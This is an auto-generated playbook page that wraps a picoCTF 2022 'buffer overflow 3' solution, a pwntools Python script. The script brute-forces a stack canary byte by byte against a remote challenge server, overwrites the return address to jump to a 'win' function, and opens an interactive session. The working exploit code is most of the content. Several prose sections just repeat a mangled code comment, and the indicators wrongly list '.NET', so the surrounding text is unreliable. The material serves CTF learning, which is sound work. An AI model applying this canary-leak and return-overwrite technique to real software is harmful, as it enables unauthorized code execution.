# buffer overflow 3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-72DFCE2C5567DD5C`
> Repository: Adamkadaban/CTFs
> Original path: 1.CTFs/PicoCTF 2022/Binary Exploitation/buffer overflow 3/exploit.py
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/PicoCTF%202022/Binary%20Exploitation/buffer%20overflow%203/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

!/bin/python3 context.log_level = 'debug' # p = process('./vuln')

## Concept

!/bin/python3 context.log_level = 'debug' # p = process('./vuln')

## Objective

Use the documented buffer overflow 3 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- buffer overflow 3
- binary_exploitation
- Python
- .NET

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/bin/python3 context.log_level = 'debug' # p = process('./vuln')

**Expected:** The script's inputs and assumptions match the target.

### exploitation: buffer overflow 3

Run the documented buffer overflow 3 script with challenge-specific values.

```python
#!/bin/python3

from pwn import *
import string

# context.log_level = 'debug'
context.log_level = 'error'

canaryOffset = 0x98 - 0x58
retOffset = 0xac - 0x9c

def leakCanary():

	payload = b'A'*canaryOffset

	canary = b''

	payloadLen = canaryOffset

	for _ in range(4): # because there are 4 bytes
		payloadLen +=1
		for c in string.printable:
			# p = process('./vuln')
			p = remote('saturn.picoctf.net', 53228)
			p.recvuntil(b'> ')
			p.sendline(str.encode(str(payloadLen)))
			p.recvuntil('> ')
			p.send(payload + canary + str.encode(c))
			response = p.recv()
			p.close()
			if b"Smashing" not in response:
				canary += str.encode(c)
				print(canary.decode() + "*"*(4-len(canary)))
				break
	return canary

def exploit(canary):
	e = ELF('./vuln')

	flagOut = b''
	# p = process('./vuln')
	p = remote('saturn.picoctf.net', 53228)

	payload = b"A"*canaryOffset
	payload += canary
	payload += b"B"*retOffset
	payload += p32(e.sym['win'])

	p.recvuntil(b'> ')

	p.sendline(str.encode(str(len(payload))))

	p.recvuntil(b'> ')

	p.send(payload)

	p.interactive()

canary = leakCanary()
print(f'Found the canary: {canary}')
exploit(canary)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `1.CTFs/PicoCTF 2022/Binary Exploitation/buffer overflow 3/exploit.py`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/PicoCTF%202022/Binary%20Exploitation/buffer%20overflow%203/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
